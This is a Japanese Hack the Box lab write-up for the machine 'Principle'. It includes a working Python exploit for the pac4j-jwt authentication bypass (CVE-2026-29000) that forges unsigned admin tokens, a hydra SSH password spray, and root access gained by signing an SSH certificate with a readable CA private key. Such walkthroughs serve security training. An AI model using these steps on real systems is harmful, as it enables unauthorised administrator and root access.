# Principle
### 基本情報
- **Hack the Box**
- **OS:Linux**
- **難易度:Medium**

---
## 列挙
### 1. ポートスキャン(nmap)
```bash
$sudo nmap -sCV 10.129.244.220
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-06-21 20:13 JST
Nmap scan report for 10.129.244.220
Host is up (0.36s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 b0:a0:ca:46:bc:c2:cd:7e:10:05:05:2a:b8:c9:48:91 (ECDSA)
|_  256 e8:a4:9d:bf:c1:b6:2a:37:93:40:d0:78:00:f5:5f:d9 (ED25519)
8080/tcp open  http-proxy Jetty
|_http-open-proxy: Proxy might be redirecting requests
|_http-server-header: Jetty
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.1 404 Not Found
|     Date: Sun, 21 Jun 2026 11:14:08 GMT
|     Server: Jetty
|     X-Powered-By: pac4j-jwt/6.0.3
|     Cache-Control: must-revalidate,no-cache,no-store
|     Content-Type: application/json
|     {"timestamp":"2026-06-21T11:14:08.242+00:00","status":404,"error":"Not Found","path":"/nice%20ports%2C/Tri%6Eity.txt%2ebak"}
|   GetRequest: 
|     HTTP/1.1 302 Found
|     Date: Sun, 21 Jun 2026 11:14:06 GMT
|     Server: Jetty
|     X-Powered-By: pac4j-jwt/6.0.3
|     Content-Language: en
|     Location: /login
|     Content-Length: 0
|   HTTPOptions: 
|     HTTP/1.1 200 OK
|     Date: Sun, 21 Jun 2026 11:14:06 GMT
|     Server: Jetty
|     X-Powered-By: pac4j-jwt/6.0.3
|     Allow: GET,HEAD,OPTIONS
|     Accept-Patch: 
|     Content-Length: 0
|   RTSPRequest: 
|     HTTP/1.1 505 HTTP Version Not Supported
|     Date: Sun, 21 Jun 2026 11:14:07 GMT
|     Cache-Control: must-revalidate,no-cache,no-store
|     Content-Type: text/html;charset=iso-8859-1
|     Content-Length: 349
|     <html>
|     <head>
|     <meta http-equiv="Content-Type" content="text/html;charset=ISO-8859-1"/>
|     <title>Error 505 Unknown Version</title>
|     </head>
|     <body>
|     <h2>HTTP ERROR 505 Unknown Version</h2>
|     <table>
|     <tr><th>URI:</th><td>/badMessage</td></tr>
|     <tr><th>STATUS:</th><td>505</td></tr>
|     <tr><th>MESSAGE:</th><td>Unknown Version</td></tr>
|     </table>
|     </body>
|     </html>
|   Socks5: 
|     HTTP/1.1 400 Bad Request
|     Date: Sun, 21 Jun 2026 11:14:09 GMT
|     Cache-Control: must-revalidate,no-cache,no-store
|     Content-Type: text/html;charset=iso-8859-1
|     Content-Length: 382
|     <html>
|     <head>
|     <meta http-equiv="Content-Type" content="text/html;charset=ISO-8859-1"/>
|     <title>Error 400 Illegal character CNTL=0x5</title>
|     </head>
|     <body>
|     <h2>HTTP ERROR 400 Illegal character CNTL=0x5</h2>
|     <table>
|     <tr><th>URI:</th><td>/badMessage</td></tr>
|     <tr><th>STATUS:</th><td>400</td></tr>
|     <tr><th>MESSAGE:</th><td>Illegal character CNTL=0x5</td></tr>
|     </table>
|     </body>
|_    </html>
| http-title: Principal Internal Platform - Login
|_Requested resource was /login
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port8080-TCP:V=7.94SVN%I=7%D=6/21%Time=6A37C77D%P=x86_64-pc-linux-gnu%r
SF:(GetRequest,A4,"HTTP/1\.1\x20302\x20Found\r\nDate:\x20Sun,\x2021\x20Jun
SF:\x202026\x2011:14:06\x20GMT\r\nServer:\x20Jetty\r\nX-Powered-By:\x20pac
SF:4j-jwt/6\.0\.3\r\nContent-Language:\x20en\r\nLocation:\x20/login\r\nCon
SF:tent-Length:\x200\r\n\r\n")%r(HTTPOptions,A2,"HTTP/1\.1\x20200\x20OK\r\
SF:nDate:\x20Sun,\x2021\x20Jun\x202026\x2011:14:06\x20GMT\r\nServer:\x20Je
SF:tty\r\nX-Powered-By:\x20pac4j-jwt/6\.0\.3\r\nAllow:\x20GET,HEAD,OPTIONS
SF:\r\nAccept-Patch:\x20\r\nContent-Length:\x200\r\n\r\n")%r(RTSPRequest,2
SF:20,"HTTP/1\.1\x20505\x20HTTP\x20Version\x20Not\x20Supported\r\nDate:\x2
SF:0Sun,\x2021\x20Jun\x202026\x2011:14:07\x20GMT\r\nCache-Control:\x20must
SF:-revalidate,no-cache,no-store\r\nContent-Type:\x20text/html;charset=iso
SF:-8859-1\r\nContent-Length:\x20349\r\n\r\n<html>\n<head>\n<meta\x20http-
SF:equiv=\"Content-Type\"\x20content=\"text/html;charset=ISO-8859-1\"/>\n<
SF:title>Error\x20505\x20Unknown\x20Version</title>\n</head>\n<body>\n<h2>
SF:HTTP\x20ERROR\x20505\x20Unknown\x20Version</h2>\n<table>\n<tr><th>URI:<
SF:/th><td>/badMessage</td></tr>\n<tr><th>STATUS:</th><td>505</td></tr>\n<
SF:tr><th>MESSAGE:</th><td>Unknown\x20Version</td></tr>\n</table>\n\n</bod
SF:y>\n</html>\n")%r(FourOhFourRequest,13B,"HTTP/1\.1\x20404\x20Not\x20Fou
SF:nd\r\nDate:\x20Sun,\x2021\x20Jun\x202026\x2011:14:08\x20GMT\r\nServer:\
SF:x20Jetty\r\nX-Powered-By:\x20pac4j-jwt/6\.0\.3\r\nCache-Control:\x20mus
SF:t-revalidate,no-cache,no-store\r\nContent-Type:\x20application/json\r\n
SF:\r\n{\"timestamp\":\"2026-06-21T11:14:08\.242\+00:00\",\"status\":404,\
SF:"error\":\"Not\x20Found\",\"path\":\"/nice%20ports%2C/Tri%6Eity\.txt%2e
SF:bak\"}")%r(Socks5,232,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nDate:\x20S
SF:un,\x2021\x20Jun\x202026\x2011:14:09\x20GMT\r\nCache-Control:\x20must-r
SF:evalidate,no-cache,no-store\r\nContent-Type:\x20text/html;charset=iso-8
SF:859-1\r\nContent-Length:\x20382\r\n\r\n<html>\n<head>\n<meta\x20http-eq
SF:uiv=\"Content-Type\"\x20content=\"text/html;charset=ISO-8859-1\"/>\n<ti
SF:tle>Error\x20400\x20Illegal\x20character\x20CNTL=0x5</title>\n</head>\n
SF:<body>\n<h2>HTTP\x20ERROR\x20400\x20Illegal\x20character\x20CNTL=0x5</h
SF:2>\n<table>\n<tr><th>URI:</th><td>/badMessage</td></tr>\n<tr><th>STATUS
SF::</th><td>400</td></tr>\n<tr><th>MESSAGE:</th><td>Illegal\x20character\
SF:x20CNTL=0x5</td></tr>\n</table>\n\n</body>\n</html>\n");
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 45.59 seconds
```
2つのTCPポートが開いている．8080でhttpsが動いているので`/etc/hosts`に`10.129.244.220 principal.htb`を追加．OpenSSH 9.6p1 Ubuntu 3ubuntu13.14より，Ubuntu 24.04 LTSがホストOSである可能性が高い．また，8080上でjettyベースのJavaウェブサーバが動いている．

pac4j-jwt/6.0.3によって動作していることも分かる．これは，Javaの主要なセキュリティエンジン「pac4j」の一部として提供されている，JSON Web Token (JWT) の生成・検証を処理するためのライブラリである．pac4jは，OAuth，SAML，JWTなどのプロトコルにおける認証と認可を処理する．

### 2. ウェブサイト(TCPポート8080)
アクセスすると`/login`にリダイレクトされる．適当なユーザー名とパスワードを入力すると一般的な認証エラーメッセージが表示される．
![alt text](images/1.png)

F12で開発者ツールを開き，Debuggerで`/static/js/app.js`を見る．その上部にはコメントでJWTの構造といくつかのエンドポイントが定義されている．

ソースコード中のコメントから，認証後に RSA-OAEP-256 + A128GCM で暗号化された JWE が Bearer トークンとして利用され，内部の JWT は RS256 で署名されていることが分かった．また，公開鍵取得用の `/api/auth/jwks` エンドポイントと，`ROLE_ADMIN`，`ROLE_MANAGER`，`ROLE_USER` の3種類のロール，および `/api/dashboard`，`/api/users`，`/api/settings` といった API の存在を確認した．
```javascript
/**
 * Principal Internal Platform - Client Application
 * Version: 1.2.0
 *
 * Authentication flow:
 * 1. User submits credentials to /api/auth/login
 * 2. Server returns encrypted JWT (JWE) token
 * 3. Token is stored and sent as Bearer token for subsequent requests
 *
 * Token handling:
 * - Tokens are JWE-encrypted using RSA-OAEP-256 + A128GCM
 * - Public key available at /api/auth/jwks for token verification
 * - Inner JWT is signed with RS256
 *
 * JWT claims schema:
 *   sub   - username
 *   role  - one of: ROLE_ADMIN, ROLE_MANAGER, ROLE_USER
 *   iss   - "principal-platform"
 *   iat   - issued at (epoch)
 *   exp   - expiration (epoch)
 */

const API_BASE = '';
const JWKS_ENDPOINT = '/api/auth/jwks';
const AUTH_ENDPOINT = '/api/auth/login';
const DASHBOARD_ENDPOINT = '/api/dashboard';
const USERS_ENDPOINT = '/api/users';
const SETTINGS_ENDPOINT = '/api/settings';
```
curlコマンドでRSA公開鍵を取得する．`n`と`e`はRSA暗号における公開鍵を構成する2つの変数である．
```bash
$curl http://principal.htb:8080/api/auth/jwks -s | jq
{
  "keys": [
    {
      "kty": "RSA",
      "e": "AQAB",
      "kid": "enc-key-1",
      "n": "lTh54vtBS1NAWrxAFU1NEZdrVxPeSMhHZ5NpZX-WtBsdWtJRaeeG61iNgYsFUXE9j2MAqmekpnyapD6A9dfSANhSgCF60uAZhnpIkFQVKEZday6ZIxoHpuP9zh2c3a7JrknrTbCPKzX39T6IK8pydccUvRl9zT4E_i6gtoVCUKixFVHnCvBpWJtmn4h3PCPCIOXtbZHAP3Nw7ncbXXNsrO3zmWXl-GQPuXu5-Uoi6mBQbmm0Z0SC07MCEZdFwoqQFC1E6OMN2G-KRwmuf661-uP9kPSXW8l4FutRpk6-LZW5C7gwihAiWyhZLQpjReRuhnUvLbG7I_m2PV0bWWy-Fw"
    }
  ]
}
```

### 3. 脆弱性([CVE-2026-29000](https://nvd.nist.gov/vuln/detail/CVE-2026-29000))
pac4j-jwt のバージョン6.3.3 より前のバージョンには，暗号化された JWT を処理する際に JwtAuthenticator に認証バイパスの脆弱性があり，リモートの攻撃者が認証トークンを偽造できる可能性がある．サーバーの **RSA 公開鍵**を所有する攻撃者は，任意のサブジェクトとロールのクレームを持つ JWE でラップされた PlainJWT を作成し，署名検証をバイパスして，管理者を含む任意のユーザーとして認証できる．

[CodeAnt AI](https://www.codeant.ai/security-research/pac4j-jwt-authentication-bypass-public-key)の記事によると，JWE 内部に署名なしの PlainJWT を含めた場合，`toSignedJWT()` が `null` を返すことで署名検証処理がスキップされることが判明した．結果として，任意のクレームを含む PlainJWT を作成し，取得した公開鍵で JWE に暗号化することで，任意ユーザーとして認証をバイパスできる．
#### 攻撃の流れ
1. サーバーのRSA公開鍵を取得する．
2. 悪意のあるJWTを作成する
3. サーバーのRSA公開鍵でJWEとして暗号化
4. 偽造トークンでエンドポイントにアクセス

## 侵入
### 1.エクスプロイトコード
JWTライブラリはアルゴリズムなしでJWTを作成しようとすると失敗するので，手動で作成するための関数を作成する．JWTは通常，それぞれBase64エンコードされた3つの部分から構成され．「.」で連結される．`create_jwt`関数ではヘッダーとクレーム（またはペイロード）を生成するが，署名は空のままである．
```python
import base64
import json
import sys
import requests
from jwcrypto import jwk, jwe
from datetime import datetime, timezone, timedelta

def create_jwt(sub, role):
    # JWT claims schema:
    # sub   - username
    # role  - one of: ROLE_ADMIN, ROLE_MANAGER, ROLE_USER
    # iss   - "principal-platform"
    # iat   - issued at (epoch)
    # exp   - expiration (epoch)
    if role not in ["ROLE_ADMIN", "ROLE_MANAGER", "ROLE_USER"]:
        raise ValueError("Invalid Role")
    
    now = datetime.now(timezone.utc)
    claims = {
        "sub": sub,
        "role": role,
        "iss": "principal-platform",
        "iat": int(now.timestamp()),
        "exp": int((now + timedelta(hours=24)).timestamp()),
    }

    header = {"alg": "none"}

    def base64_url(data: bytes) -> str:
        return base64.urlsafe_b64encode(data).decode().rstrip("=")
    
    header_b64 = base64_url(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = base64_url(json.dumps(claims, separators=(",", ":")).encode())
    jwt = f"{header_b64}.{payload_b64}."

    print(f"[+] Created plain JWT for {role}: {sub}")
    return jwt

if len(sys.argv) < 2:
    print(f'usage: {sys.argv[0]} <host> [port]')
    print('port defaults to 8080')
    sys.exit()

host = sys.argv[1]
port = sys.argv[2] if len(sys.argv) > 2 else 8080

# RSA公開鍵を取得
resp = requests.get(f'http://{host}:{port}/api/auth/jwks')
jwks = resp.json()
if len(jwks.get("keys", [])) > 0:
    print(f'[+] Fetched {len(jwks["keys"])} public key(s)')
else:
    print(f'[-] Failed to fetch public keys')
    sys.exit()

rsa_key = jwk.JWK(**[k for k in jwks["keys"] if k["kty"] == "RSA"][0])
print(f"[+] Got RSA key: kid={rsa_key.get('kid', 'n/a')}")

# JWTを偽造して暗号化
jwt = create_jwt(sub="test", role="ROLE_ADMIN")
token = jwe.JWE(
    plaintext=jwt.encode(),
    protected=json.dumps({"alg": "RSA-OAEP-256", "enc": "A256GCM"}),
    recipient=rsa_key,
)
forged = token.serialize(compact=True)
print("[+] Forged JWE token:")
print(forged)
```

```bash
$python3 exploit.py 10.129.244.220
[+] Fetched 1 public key(s)
[+] Got RSA key: kid=enc-key-1
[+] Created plain JWT for ROLE_ADMIN: test
[+] Forged JWE token:
eyJhbGciOiAiUlNBLU9BRVAtMjU2IiwgImVuYyI6ICJBMjU2R0NNIn0.k5W74yiabEg_91veUOF85pu-H6PhMDvZFi6rDwlO-6gFMO7y2QFzWIdp6SY_x-SrKFvtK2N-S9yPjIxX5EEYoM-MHgTKixmeTI-cLxUaQ8ZgugNijU2wPR-JFIcpVGE3z0ml4n3E826DD-VywM41Cx7Y_8h2PR9LeY35q2jo02Ht2YI8M-RRzrRbvohDO26C-SAKQFnV6IqHTt-uLzTVMFGJb13RfqlyPv6iTnOm_bBW9V9BgoHwlKGQUgVXuYHImbbYk2iBK0qGgv2ZbPB23WOlyTlRke2hyDRYWyaCIij6pZ1znZbpXj7YaG9CUgjg93ctVB8gB6oM8GKHp_STNA.Trj_1vFqvyaWNEiY.qkqWTGUf9zGnmTqIVmBoI2wv8_rUliQPJ4tG2N_KFPmF0cR_u5Km8yJ1lFfSMqRnS8cUFa6MDp98aGmrdVJG4dbAiyRuZC-BXQ-u11R8uo4qF6tKJq7W4f7_Jag5T92qtvCUMKWm-aDvE64LLVHNJdnFA_hhoAcLz5HbbvjKH8oR4YfpsItA_9e2B91z9rWna8oGlQ.Xyu3FTHXxdzS3zPG86nxNQ
```

`app.js`ファイルでは，TokenManagerのクラスが定義されている．これはJWTがセッションストレージに`auth_token`という名前で保存されていることを示す．
```javascript
// Token management
class TokenManager {
    static getToken() {
        return sessionStorage.getItem('auth_token');
    }

    static setToken(token) {
        sessionStorage.setItem('auth_token', token);
    }

    static clearToken() {
        sessionStorage.removeItem('auth_token');
    }

    static isAuthenticated() {
        return !!this.getToken();
    }

    static getAuthHeaders() {
        const token = this.getToken();
        return token ? { 'Authorization': `Bearer ${token}` } : {};
    }
}
```
ブラウザの開発者ツールコンソールを使用して．生成したトークンを保存する．

![alt text](images/2.png)

この状態でログインすると，ダッシュボードを確認できる．

![alt text](images/3.png)

### 2. ダッシュボード列挙
Users > User Managementではユーザーリストが表示されていた．

![alt text](images/5.png)

Settings > System Settings > Securityの項目で`encryptionKey`として`D3pl0y_$$H_Now42!`が分かった．
これは，特殊文字を含む人間が読める文字列なので，パスワードの可能性が高い．

![alt text](images/4.png)

### 3. パスワードスプレー
ユーザーリストの内容をusers.txtに保存し，暗号化キーをSSHに対するパスワードとしてスプレーする．`hydra`を利用する．

```bash
$cat users.txt 
admin
svc-deploy
jthompson
amorales
bwright
kkumar
mwilson
lzhang
```

パスワードには特殊文字が含まれるので，シングルクォーテーションで囲む．
```bash
$hydra -L users.txt -p 'D3pl0y_$$H_Now42!' ssh://10.129.244.220
Hydra v9.4 (c) 2022 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-06-21 22:54:20
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 8 tasks per 1 server, overall 8 tasks, 8 login tries (l:8/p:1), ~1 try per task
[DATA] attacking ssh://10.129.244.220:22/
[22][ssh] host: 10.129.244.220   login: svc-deploy   password: D3pl0y_$$H_Now42!
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-06-21 22:54:29
```
`svc-deploy`でSSH接続できることが分かった．

### 4. ユーザフラグの入手
ユーザー名`svc-deploy`とパスワード`D3pl0y_$$H_Now42!`でSSH接続する．ユーザーフラグを入手する．
```bash
$ssh svc-deploy@10.129.244.220 
```

![alt text](images/6.png)

## 内部探索
### 1. 列挙
`user.txt`以外は，svc-deployのホームディレクトリは価値のあるものはない．
```bash
svc-deploy@principal:~$ ls -la
total 32
drwxr-x--- 4 svc-deploy svc-deploy 4096 Jun 21 11:37 .
drwxr-xr-x 3 root       root       4096 Mar 11 04:22 ..
-rw-r--r-- 1 svc-deploy svc-deploy    0 Jun 21 11:37 .bash_history
-rw-r--r-- 1 svc-deploy svc-deploy  220 Mar 31  2024 .bash_logout
-rw-r--r-- 1 svc-deploy svc-deploy 3771 Mar 31  2024 .bashrc
drwx------ 2 svc-deploy svc-deploy 4096 Mar 11 04:22 .cache
-rw-r--r-- 1 svc-deploy svc-deploy  807 Mar 31  2024 .profile
drwx------ 2 svc-deploy svc-deploy 4096 Mar 11 04:22 .ssh
-rw-r----- 1 root       svc-deploy   33 Jun 21 11:37 user.txt
```
このユーザーは`sudo`実行できない．
```bash
svc-deploy@principal:~$ sudo -l
[sudo] password for svc-deploy: 
Sorry, user svc-deploy may not run sudo on principal.
```
このユーザーは別のグループ`deployers`に所属している．
```bash
svc-deploy@principal:~$ id
uid=1001(svc-deploy) gid=1002(svc-deploy) groups=1002(svc-deploy),1001(deployers)
```
`deployers`のグループに権限のあるファイルを表示させる．`/opt/principal/README.txt`が存在していることが分かった．
```bash
svc-deploy@principal:~$ find / -group deployers 2>/dev/null
/etc/ssh/sshd_config.d/60-principal.conf
/opt/principal/ssh
/opt/principal/ssh/README.txt
/opt/principal/ssh/ca
```
`/opt/principal/ssh`のディレクトリに移動し，3つのファイルがあることを確認した．
```bash
svc-deploy@principal:/opt/principal/ssh$ ls
README.txt  ca  ca.pub
```
README.txtを表示させる．
```bash
$ cat /opt/principal/ssh/README.txt
CA keypair for SSH certificate automation.

This CA is trusted by sshd for certificate-based authentication.
Use deploy.sh to issue short-lived certificates for service accounts.

Key details:
  Algorithm: RSA 4096-bit
  Created: 2025-11-15
  Purpose: Automated deployment authentication
```
残りの2つのファイルは，秘密鍵と公開鍵のペアである．

```bash
svc-deploy@principal:/$ cat /etc/ssh/sshd_config.d/60-principal.conf
# Principal machine SSH configuration
PubkeyAuthentication yes
PasswordAuthentication yes
PermitRootLogin prohibit-password
TrustedUserCAKeys /opt/principal/ssh/ca.pub
```
`PubkeyAuthentication　yes`は公開鍵認証・証明書認証を有効化する．`PermitRootLogin prohibit-password`はrootのパスワードログインは禁止し，証明書認証ならログイン可能としている．`TrustedUserCAKeys /opt/principal/ssh/ca.pub`は，このCA公開鍵で検証に成功したユーザ―証明書を信頼する．したがって，CA秘密鍵でrootプリンシパルのSSH証明書を発行できれば，rootとしてログインができる
### 2. 権限昇格
鍵のキーを作成する．
```bash
┌─[user@parrot]─[~/HTB/principal]
└──╼ $ssh-keygen -t ed25519 -f root-ssh
Generating public/private ed25519 key pair.
Enter passphrase (empty for no passphrase): 
Enter same passphrase again: 
Your identification has been saved in root-ssh
Your public key has been saved in root-ssh.pub
The key fingerprint is:
SHA256:JVR+9C4ClbhZHwP2ZzR9735SubC95YLppbT89i6RcJ8 user@parrot
The key's randomart image is:
+--[ED25519 256]--+
|        .o=o. o. |
|       ..+oooo .o|
|        o+o.oo+ o|
|        o+ .o+. .|
|        S . .o.+o|
|           . ooE+|
|            .o=+o|
|           oo==++|
|           .=o.B*|
+----[SHA256]-----+
```
CA鍵を用いて署名する．`ssh-keygen -s`で署名する．
CA鍵を自身のマシン上にコピーし，所有者以外が読めない権限にする．
```bash
chmod 600 ca
```
```bash
┌─[user@parrot]─[~/HTB/principal]
└──╼ 
┌─[user@parrot]─[~/HTB/principal]
└──╼ $ssh-keygen -s ca -I test -n root root-ssh
Signed user key root-ssh-cert.pub: id "test" serial 0 for root valid forever
┌─[user@parrot]─[~/HTB/principal]
└──╼ $cat root-ssh-cert.pub 
ssh-ed25519-cert-v01@openssh.com AAAAIHNzaC1lZDI1NTE5LWNlcnQtdjAxQG9wZW5zc2guY29tAAAAINE3GrkkWkLUKewnMnm66pe4WlwkKM54QavbV85BpxNwAAAAIBnYMPxKz2cpz8PF26GF6C5EBVS9ZWcJCxMtWAfcOrLrAAAAAAAAAAAAAAABAAAABHRlc3QAAAAIAAAABHJvb3QAAAAAAAAAAP//////////AAAAAAAAAIIAAAAVcGVybWl0LVgxMS1mb3J3YXJkaW5nAAAAAAAAABdwZXJtaXQtYWdlbnQtZm9yd2FyZGluZwAAAAAAAAAWcGVybWl0LXBvcnQtZm9yd2FyZGluZwAAAAAAAAAKcGVybWl0LXB0eQAAAAAAAAAOcGVybWl0LXVzZXItcmMAAAAAAAAAAAAAAhcAAAAHc3NoLXJzYQAAAAMBAAEAAAIBALqXE1LMlAVTcr/QUspyLUFmv4cvVRNDjnLyfOW7S1VoIVyW4RlnI+7fCALhdsIaaKGbzDKgGAlcjoFnJFOmLOYclkCM2a+L2dxShLTpGmX6gC/wTca6B1xCiCVI/s16bQmemYeg4v8W1K1oo9O2gRgdZzetV3pgEZ9cKsXSUSAWxBzAU4uQ+hLfkh2dmpyPe8G3PsCyh3aqJbO2TqXZQeNnKtQpTGJERFeyvu421j3FKADUKWFl3HcxQTWKe2RtSB0ULXJhdL6Wy+VQP83nhhgtIofsZWwwXNX9xazGDHzP0J+AO9L4zQFVGsaIROZxjWMAs5OWfs8KcuXa8LVGvSPtu2730NisuZiPgv06AqMd5fsidVAIaehEdalOHKndaZ2daiCECLIAu6Ivf1ddCl6fa3sZB37NPlBu/YektbiG5Upehj7bYpJtWwCEUB7GBnLTh/EpnDozljPMgDbwlachd0JvF1iFWbxDOWcocSEjYnVP/3CtS8EVBATGZeu38ceYlmuM1+OR3i1SxqsuUA0nuKU0w1LOTdC4mna3YjsgE7ok7x5C3mMQVI9u0hq/27y8+xMsxGMx+umrGIAD5UCjPN45hksSEJZq1ZNDDrDOmdv36p8ChCPWQaE9N6U62Z0vHx0m2pLDk7gcwCGWci2OqvGvnv7ffcWDWJqoG+yZAAACFAAAAAxyc2Etc2hhMi01MTIAAAIAsvit6e+DCoxm+hL46v5I89JMbZcSS5cZ3ItQHEAjqgTnPbJAxdVg8VWgBV6bW001cX2Kn0sUZ9uBMj7R312ADruvh+tEFsEDAzUOvjyifXSBZbTA/AM9u3APiqlgUYbKojT9zmjPfBf+PNZCAN8K73x//qcsjH6H2C+oxazgyLQFlplC89wgZPrQhI1Lf5wI+kNwM71VWbt6Fb1VKYRMkHERRp3wchKktopXvYir7Mq82XERUsDjbsvqjhHX8E9GbfI8V07Zr2AsY1h1dypt6fL1u5uSS0Xj6/fYl9sFGmPGGehd8Z4DlLEYZ4alZRzNcs89Y9QlNblG1Cwg9gUogJd7+kHaWyQbm3KYfJXnRz3jJxG9A8gzd/mkckmDyW1iUEL5PP74gzpKv2yNQCX51LE/76ABU37u7tddiSH8wW28ip/unWxXSIleg+s8hybB6+KoAjs4JDaNmN2RvpD94+2VuAEe+gHgvWp01/4YNSUUy71/jI2Tyx5BtOGgumHg3CVcBVo+G6soKmgBT92wNEfkF7v+7OueXGFa/eDa8xJIfEJ3o+6EJV7rtBrAkvn+zIfnx9CjF8FVPqlh969NxMLxR1meV3fHZoa6ZgmalgDgoVgHse0w073R3IER7duzduVmQRlsvuN++I6H/nxHl6H3R6xGDBC9TKRdmwWo2jI= user@parrot
```
### ルートフラグの奪取
```bash
$ssh -i root-ssh root@10.129.244.220
Welcome to Ubuntu 24.04.4 LTS (GNU/Linux 6.8.0-101-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.
Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings

root@principal:~#
```
![alt text](images/7.png)